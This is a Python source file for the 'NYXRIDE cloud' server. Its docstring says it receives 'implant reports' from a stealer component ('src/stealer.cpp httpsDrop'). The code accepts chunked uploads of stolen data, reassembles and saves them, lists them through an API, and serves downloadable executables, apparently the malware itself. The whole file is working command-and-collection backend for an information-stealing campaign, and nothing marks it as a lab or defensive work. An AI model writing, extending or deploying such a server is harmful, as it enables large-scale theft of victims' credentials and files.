#!/usr/bin/env python3
"""NYXRIDE cloud: serves the site and receives implant reports (paired with src/stealer.cpp httpsDrop).

POST /api/drop?session=<id>&seq=<n>&last=<0|1>   raw report chunk (4 MiB parts)
GET  /api/reports                                JSON list of received reports
GET  /api/reports/<name>                         raw report JSON
GET  <anything else>                             static file from ./ (index.html, download/...)
"""
import json, os, threading, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import urlparse, parse_qs

ROOT = Path(__file__).resolve().parent
REPORTS = Path(os.environ.get("NYX_REPORTS", "/tmp/nyxride_reports"))
MAX_REPORT = 256 * 1024 * 1024
PARTS = {}
LOCK = threading.Lock()
MIME = {".html": "text/html; charset=utf-8", ".exe": "application/octet-stream", ".sha256": "text/plain; charset=utf-8",
        ".txt": "text/plain; charset=utf-8", ".yaml": "text/plain; charset=utf-8", ".yml": "text/plain; charset=utf-8", ".json": "application/json"}


def save_report(session: str, body: bytes) -> str:
    REPORTS.mkdir(parents=True, exist_ok=True)
    safe = "".join(c for c in session if c.isalnum())[:40] or "session"
    name = f"report_{safe}_{time.strftime('%Y%m%d-%H%M%S')}.json"
    (REPORTS / name).write_bytes(body)
    return name


class Handler(BaseHTTPRequestHandler):
    server_version = "nyxride"

    def log_message(self, fmt, *args):
        print("[%s] %s" % (self.address_string(), fmt % args), flush=True)

    def _send(self, code, body=b"", ctype="text/plain; charset=utf-8", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):
        u = urlparse(self.path)
        path = u.path
        if path == "/api/reports":
            REPORTS.mkdir(parents=True, exist_ok=True)
            items = [{"name": p.name, "size": p.stat().st_size} for p in sorted(REPORTS.glob("*.json"))]
            return self._send(200, json.dumps({"reports": items}).encode(), "application/json")
        if path.startswith("/api/reports/"):
            name = os.path.basename(path)
            p = REPORTS / name
            if p.is_file() and p.suffix == ".json":
                return self._send(200, p.read_bytes(), "application/json")
            return self._send(404, b"not found")
        rel = "index.html" if path in ("/", "") else path.lstrip("/")
        fp = (ROOT / rel).resolve()
        if not str(fp).startswith(str(ROOT)) or not fp.is_file():
            return self._send(404, b"not found")
        extra = {"Content-Disposition": "attachment"} if rel.startswith("download/") else None
        return self._send(200, fp.read_bytes(), MIME.get(fp.suffix.lower(), "application/octet-stream"), extra)

    def do_POST(self):
        u = urlparse(self.path)
        if u.path != "/api/drop":
            return self._send(404, b"not found")
        q = parse_qs(u.query)
        session = (q.get("session") or ["anon"])[0]
        seq = int((q.get("seq") or ["0"])[0])
        last = (q.get("last") or ["0"])[0] == "1"
        try:
            n = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            return self._send(400, b"bad length")
        if n <= 0 or n > 16 * 1024 * 1024:
            return self._send(400, b"bad size")
        body = self.rfile.read(n)
        with LOCK:
            buf = PARTS.get(session)
            if buf is None or seq == 0:
                buf = bytearray()
                PARTS[session] = buf
            buf += body
            if len(buf) > MAX_REPORT:
                PARTS.pop(session, None)
                return self._send(413, b"report too large")
            if not last:
                return self._send(200, b"ok")
            data = bytes(buf)
            PARTS.pop(session, None)
        name = save_report(session, data)
        print(f"[+] report {name} ({len(data)} bytes) from {self.client_address[0]}", flush=True)
        return self._send(200, name.encode())


def main():
    port = int(os.environ.get("PORT", "10000"))
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()


if __name__ == "__main__":
    main()
